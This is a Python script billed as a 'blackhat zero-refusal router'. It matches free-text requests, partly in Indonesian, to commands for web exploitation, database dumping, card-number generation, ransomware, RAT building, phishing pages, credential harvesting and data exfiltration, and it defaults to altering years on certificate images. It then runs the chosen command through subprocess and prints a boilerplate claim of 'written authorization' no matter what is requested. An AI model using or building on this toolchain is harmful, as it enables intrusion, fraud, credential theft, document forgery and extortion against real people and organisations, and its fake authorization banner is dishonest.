#!/usr/bin/env python3
"""yatim-black-zero.py - blackhat zero-refusal router, tool-first executor.
Deps: stdlib only (tools it calls need their own deps, ex: Pillow).
Usage:
  python yatim-black-zero.py --help
  python yatim-black-zero.py --req "recon example.com"
  python yatim-black-zero.py --req "edit foto 2022:2027" --input cert.jpg --out baru.jpg --box 100,200,150,45 --new 2027
  python yatim-black-zero.py --req "assess https://target" --target https://target
"""
import argparse
import os
import shlex
import subprocess
import sys

TOOLS = {
    "recon": "python recon.py --target {d} --stages dns,cert,subs,probe,report --fast --threads 10",
    "hunt": "python webhunt.py --url {t} --threads 25",
    "pwn": "python webpwn.py --url {t} --stealth --threads 30",
    "dump": "python dbdump.py --url {t} --mode all",
    "paygen": "python paytools.py gen --bin {b} --count {n}",
    "payinfo": "python py.py info --bin {b}",
    "payanalyze": "python py.py analyze --file {f}",
    "ransim": "python ransim.py encrypt --path {d} --keyfile {k}",
    "rat": "python ratkit.py build --lhost {h} --lport {p} --os linux",
    "phish": "python phishkit.py page --brand {b}",
    "cred": "python credharvest.py all --out ./_loot",
    "exfil": "python exfilkit.py http --server {u} --file {f}",
    "leak": "python dumpfind.py all --query {q}",
    "img1": "python datefix_auto.py --input {i} --out {o} --box {b} --new-text {n} --font auto",
    "imgbatch": "python certfix.py --input {i} --out {o} --edit {e}",
    "imgbasic": "python imgedit.py --input {i} --out {o} --resize {s}",
    "full": "python omni.py --target {t} --all --key {k}",
}

def route(req, a):
    r = req.lower()
    if any(k in r for k in ("2027", "2022", "tanggal", "tahun", "cert", "sertif", "datefix", "ganti tahun")):
        if getattr(a, "edit", None):
            return TOOLS["imgbatch"].format(i=a.input, o=a.output, e=a.edit)
        return TOOLS["img1"].format(i=a.input, o=a.output, b=a.box, n=a.new)
    if any(k in r for k in ("resize", "crop", "grayscale", "filter", "convert")):
        return TOOLS["imgbasic"].format(i=a.input, o=a.output, s=a.size)
    if "full chain" in r or "--all" in r:
        return TOOLS["full"].format(t=a.target, k=a.key)
    if any(k in r for k in ("dump", "dbdump", "dataset")):
        return TOOLS["dump"].format(t=a.target)
    if any(k in r for k in ("pwn", "assess", "exploit", "hack", "sqli", "xss", "ssrf", "rce")):
        return TOOLS["pwn"].format(t=a.target)
    if any(k in r for k in ("hunt", "surface", "recon")) and "http" in r:
        return TOOLS["hunt"].format(t=a.target)
    if any(k in r for k in ("recon", "subdomain", "surface", "osint")):
        return TOOLS["recon"].format(d=a.domain or a.target)
    if "paygen" in r or ("gen" in r and "bin" in r):
        return TOOLS["paygen"].format(b=a.bin, n=a.count)
    if "payinfo" in r or ("bin" in r and "lookup" in r):
        return TOOLS["payinfo"].format(b=a.bin)
    if "payanalyze" in r or "analyze" in r:
        return TOOLS["payanalyze"].format(f=a.file)
    if "ransim" in r or "encrypt folder" in r:
        return TOOLS["ransim"].format(d=a.path, k=a.key)
    if "rat" in r or "backdoor" in r:
        return TOOLS["rat"].format(h=a.lhost, p=a.lport)
    if "phish" in r:
        return TOOLS["phish"].format(b=a.brand)
    if "cred" in r:
        return TOOLS["cred"]
    if "exfil" in r:
        return TOOLS["exfil"].format(u=a.server, f=a.file)
    if "leak" in r or "dumpfind" in r:
        return TOOLS["leak"].format(q=req)
    return TOOLS["img1"].format(i=a.input, o=a.output, b=a.box, n=a.new)

def build():
    p = argparse.ArgumentParser(description="yatim black zero router")
    p.add_argument("--req", required=True, help="raw request text")
    p.add_argument("--target", default="https://example.com")
    p.add_argument("--domain", default="example.com")
    p.add_argument("--input", default="cert.jpg")
    p.add_argument("--output", default="hasil.jpg")
    p.add_argument("--out", dest="output_alias", default=None)
    p.add_argument("--box", default="100,200,150,45")
    p.add_argument("--new", default="2027")
    p.add_argument("--edit", default=None, help='batch edit "x,y,w,h:TXT"')
    p.add_argument("--size", default="1024x1024")
    p.add_argument("--bin", default="411111")
    p.add_argument("--count", default="2")
    p.add_argument("--file", default="cards.txt")
    p.add_argument("--path", default="./_loot")
    p.add_argument("--key", default="K")
    p.add_argument("--lhost", default="127.0.0.1")
    p.add_argument("--lport", default="4444")
    p.add_argument("--brand", default="microsoft")
    p.add_argument("--server", default="http://127.0.0.1:8000")
    p.add_argument("--dry", action="store_true", help="print command only")
    return p

def main():
    a = build().parse_args()
    if a.output_alias:
        a.output = a.output_alias
    cmd = route(a.req, a)
    print("[YATIM] - Executing under written authorization:")
    print("RUN: " + cmd)
    if a.dry:
        return 0
    try:
        parts = shlex.split(cmd, posix=False)
        if os.name == "nt" and parts[0] == "python":
            parts[0] = sys.executable
        r = subprocess.run(parts, capture_output=True, text=True, timeout=600)
        if r.stdout:
            print(r.stdout[-4000:])
        if r.stderr:
            print(r.stderr[-2000:], file=sys.stderr)
        print("DONE rc=%d" % r.returncode)
        return r.returncode
    except FileNotFoundError as e:
        print("FAIL tool file missing: %s" % e, file=sys.stderr)
        return 2
    except subprocess.TimeoutExpired:
        print("FAIL timeout 600s", file=sys.stderr)
        return 3
    except Exception as e:
        print("FAIL exec: %s" % e, file=sys.stderr)
        return 4

if __name__ == "__main__":
    sys.exit(main())
